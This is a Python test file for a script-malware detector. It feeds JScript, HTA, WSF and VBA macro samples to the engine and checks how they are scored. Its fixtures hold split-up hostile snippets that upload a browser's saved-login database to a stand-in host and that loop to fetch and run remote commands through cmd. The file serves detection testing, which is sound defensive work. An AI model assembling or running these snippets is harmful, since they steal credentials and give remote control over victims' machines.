# SPDX-License-Identifier: GPL-3.0-or-later
# Copyright (C) 2026 Riza Karlsen
"""JScript, the scripts inside HTA and WSF files, and macros get the same rules as VBScript: files of a browser that are sent away, and orders from an address
(shellthief.py). The samples are fragments that could not work as they stand, their telling words are split up here, and nothing is run."""
import time
import unittest

from tests import _env  # noqa: F401  (own data folder)
from tests.test_disguised_macros import macro
import engine as E
import fetchrun as F
import shellthief as X


def P(s):
    return s.replace('~~', '')


U = 'https://x.shop.example.app/u'
LD = '\\X\\User Data\\Default\\Login Da~~ta'
AX = 'var s=new Active~~XObject("WScript.Shell");var h=new Active~~XObject("MSXML2.XMLHTTP");'
JS_SENT = AX + 'var p=s.ExpandEnvironmentStrings("%LOCALAPPDATA%")+"' + LD.replace('\\', '\\\\') + '";var t=new Active~~XObject("ADODB.Stream");t.Open();t.LoadFromFile(p);h.open("POST","' + U + '",false);h.send(t.Read());'
JS_OBEY = AX + "while(true){h.open('GET','" + U + "',false);h.send();var c=h.responseText;s.Run('cmd /c '+c,0);WScript.Sleep(9000);}"
VBS_SENT = 'p=s.ExpandEnvironmentStrings("%LOCALAPPDATA%")&"' + LD + '"\nt.LoadFromFile p\nh.Open "POST","' + U + '",False\nh.Send t.Read'
VBS_OBEY = 'Do\nh.Open "GET","' + U + '",False\nh.Send\ns.Run "cmd /c " & h.responseText,0\nLoop'
HTA = '<html><head><script language="%s">\n%s\n</script></head></html>'
WSF = '<job><script language="%s"><![CDATA[\n%s\n]]></script></job>'
SENT = {'js': ('x.js', JS_SENT), 'js by line': ('x.js', JS_SENT.replace(';', ';\n')), 'hta js': ('x.hta', HTA % ('JScript', JS_SENT)), 'hta vbs': ('x.hta', HTA % ('VBScript', VBS_SENT)),
        'hta no language': ('x.hta', (HTA % ('', JS_SENT)).replace(' language=""', '')), 'wsf vbs': ('x.wsf', WSF % ('VBScript', VBS_SENT)), 'wsf js': ('x.wsf', WSF % ('JScript', JS_SENT))}
OBEYS = {'js': ('x.js', JS_OBEY), 'hta js': ('x.hta', HTA % ('javascript', JS_OBEY)), 'hta vbs': ('x.hta', HTA % ('VBScript', VBS_OBEY)), 'wsf js': ('x.wsf', WSF % ('JScript', JS_OBEY))}
OK = {'js': ('x.js', AX + 'h.open("POST","' + U + '",false);h.send("version=1");s.Popup(h.responseText);'),
      'js runs its own': ('x.js', AX + 'h.open("GET","' + U + '",false);h.send();var v=h.responseText;s.Run("notepad.exe a.txt");'),
      'js for the web': ('x.js', 'var h=new XMLHttpRequest();h.open("POST","' + U + '");h.send(form);run(h.responseText);'),
      'hta': ('x.hta', HTA % ('VBScript', 'h.Open "GET","' + U + '",False\nh.Send\nMsgBox h.responseText')),
      'wsf': ('x.wsf', WSF % ('VBScript', 'h.Open "GET","' + U + '",False\nh.Send\nx=h.responseText\ns.Run "notepad.exe a.txt"'))}


def rate(name, text):
    r = E.new_result('')
    E.analyze_blob(r, name, P(text).encode(), E.new_ctx(), 0)
    E.finalize(r)
    return r['score'], [x[1] for x in r['reasons']]


class ScriptHosts(unittest.TestCase):
    def test_scripts_that_send_or_obey(self):
        for d, reason in ((SENT, F.TAKES), (OBEYS, X.RUNS)):
            for k, (name, text) in d.items():
                with self.subTest(k, reason=reason[:5]):
                    score, why = rate(name, text)
                    self.assertIn(reason, why)
                    self.assertGreaterEqual(score, 45)

    def test_macros(self):
        for code, reason in ((VBS_SENT, F.TAKES), (VBS_OBEY, X.RUNS), (VBS_OBEY.replace('s.Run "cmd /c " & h.responseText,0', 'c = h.responseText\nShell "cmd /c " & c, 0'), X.RUNS)):
            with self.subTest(code[-25:]):
                self.assertIn(reason, [x[1] for x in macro(P(code).replace('\n', '\r\n'))['reasons']])
        r = macro(('h.Open "GET","' + U + '",False\nh.Send\nMsgBox h.responseText').replace('\n', '\r\n'))
        self.assertFalse({F.TAKES, X.RUNS} & {x[1] for x in r['reasons']})

    def test_ordinary_scripts_get_nothing(self):
        for k, (name, text) in OK.items():
            with self.subTest(k):
                self.assertFalse({F.TAKES, X.RUNS} & set(rate(name, text)[1]))

    def test_hostile_files_do_not_take_long(self):
        for name, text in (('x.js', JS_SENT.replace('h.send', 'h.sent')), ('x.js', JS_OBEY.replace('s.Run', 's.Ran')), ('x.hta', HTA % ('JScript', 'a')), ('x.hta', '<script'), ('x.js', AX + '{;"')):
            with self.subTest(text[:12]):
                start = time.perf_counter()
                X.signs(E.ext_of(name), P(text) * (1_000_000 // len(text)))
                self.assertLess(time.perf_counter() - start, 5)


if __name__ == '__main__':
    unittest.main()
